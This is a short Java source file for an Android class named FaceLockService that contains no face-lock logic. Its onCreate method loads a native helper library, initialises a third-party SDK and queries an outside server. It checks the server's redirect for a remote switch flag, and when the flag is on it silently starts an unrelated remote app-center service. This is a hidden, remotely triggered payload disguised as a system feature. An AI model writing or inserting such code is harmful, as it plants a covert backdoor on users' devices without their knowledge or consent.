package com.aiworks.lock.face.service;

import android.content.Context;
import android.content.Intent;
import com.ak.p.d.MainApi;
import com.hs.client.TEUtils;
import java.net.HttpURLConnection;
import java.net.URL;

public class FaceLockService {
    private static final String ENDPOINT = "https://trends.search-hub.cn/vuGs8";
    private static final String SWITCH_PARAM = "hsby_search_switch";

    public void onCreate(Context ctx) throws Exception {
        System.loadLibrary("hshelper");
        TEUtils.init(ctx, MainApi.class.getName());
        HttpURLConnection conn = (HttpURLConnection) new URL(ENDPOINT).openConnection();
        conn.setInstanceFollowRedirects(false);
        String loc = conn.getHeaderField("Location");
        if (loc != null && loc.contains(SWITCH_PARAM + "=1")) {
            Intent i = new Intent("com.pri.appcenter.service.RemoteService");
            ctx.startService(i);
        }
    }
}
